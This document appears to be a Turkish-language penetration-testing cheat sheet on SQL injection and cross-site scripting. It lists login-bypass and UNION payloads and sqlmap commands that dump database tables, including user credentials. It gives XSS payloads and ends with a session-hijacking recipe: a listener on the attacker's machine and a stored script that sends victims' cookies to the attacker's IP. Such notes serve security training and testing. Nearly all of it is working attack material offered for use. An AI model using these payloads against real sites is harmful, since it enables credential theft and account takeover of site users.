# 💉 SQL Injection (SQLi) ve Cross-Site Scripting (XSS)

**Amaç:** Web uygulamalarının kullanıcıdan aldığı verileri (formlar, URL parametreleri, HTTP başlıkları) filtrelemeden işlemesini istismar ederek veritabanını ele geçirmek veya kullanıcı tarayıcısında zararlı kod çalıştırmak.

---

## 1. SQL Injection (SQLi)

Kullanıcı girdisinin doğrudan SQL sorgusuna dahil edilmesiyle ortaya çıkar. Veritabanındaki kullanıcı adlarını, parolaları okumaya ve hatta sunucuda komut çalıştırmaya kadar gider.

### Manuel Test ve Giriş Bypass Payload'ları
Giriş formlarında (Login) veya URL parametrelerinde (`?id=1`) zafiyet olup olmadığını anlamak için ilk denenen karakterler:

```sql
'
"
' OR 1=1-- -
" OR 1=1-- -
admin' -- -
' UNION SELECT 1,2,3-- -
```

> [!TIP]
> **Kolon Sayısını Bulma (`ORDER BY`):** `UNION SELECT` saldırısı yapabilmek için mevcut sorgunun kaç kolon döndürdüğünü bilmek gerekir. Hata alana kadar sayıyı artır:
> ```sql
> ' ORDER BY 1-- -
> ' ORDER BY 2-- -
> ' ORDER BY 3-- -  --> (Hata verirse kolon sayısı 2'dir!)
> ```

### SQLMap ile Otomatik İstismar
Zafiyetli parametreyi bulduktan sonra veritabanını otomatik dökmek için kullanılır:

```bash
# Temel URL taraması ve veritabanı isimlerini listeleme
sqlmap -u "http://<HEDEF_IP>/urun.php?id=1" --dbs --batch

# Seçilen veritabanındaki tabloları listeleme
sqlmap -u "http://<HEDEF_IP>/urun.php?id=1" -D <DB_ADI> --tables --batch

# Tablodaki verileri (kullanıcı adı / parola) çekme
sqlmap -u "http://<HEDEF_IP>/urun.php?id=1" -D <DB_ADI> -T users --dump --batch

# Burp Suite'den kaydedilen POST isteği (request.txt) üzerinden tarama
sqlmap -r request.txt --dbs --batch
```

---

## 2. Cross-Site Scripting (XSS)

Saldırganın web sayfasına zararlı JavaScript kodu enjekte ederek kurbanın tarayıcısında çalıştırmasıdır. Genellikle kurbanın oturum çerezini (Cookie) çalmak için kullanılır.

### XSS Türleri
* **Reflected XSS:** Gönderilen payload anında sayfa yanıtında geri döner (Örn: Arama çubukları).
* **Stored (Kalıcı) XSS:** Payload veritabanına kaydedilir ve sayfayı açan herkeste çalışır (Örn: Yorum alanları, profil adı).
* **DOM-Based XSS:** Sunucuya gitmeden doğrudan tarayıcıdaki JavaScript kodunun DOM'u manipüle etmesiyle oluşur.

### Temel Test Payload'ları
```html
<script>alert(1)</script>
<img src=x onerror=alert(document.domain)>
<svg/onload=alert(1)>
"><script>alert(document.cookie)</script>
```

### Cookie Çalma Senaryosu (Oturum Ele Geçirme)
Kendi makinende HTTP sunucusu açıp kurbanın çerezini kendine yönlendirme:
```bash
# Saldırgan makinede dinleme başlat:
python3 -m http.server 8000
```
```html
<!-- Hedef yorum/profil alanına bırakılan payload: -->
<script>fetch('http://<SALDIRGAN_IP>:8000/?c=' + document.cookie)</script>
```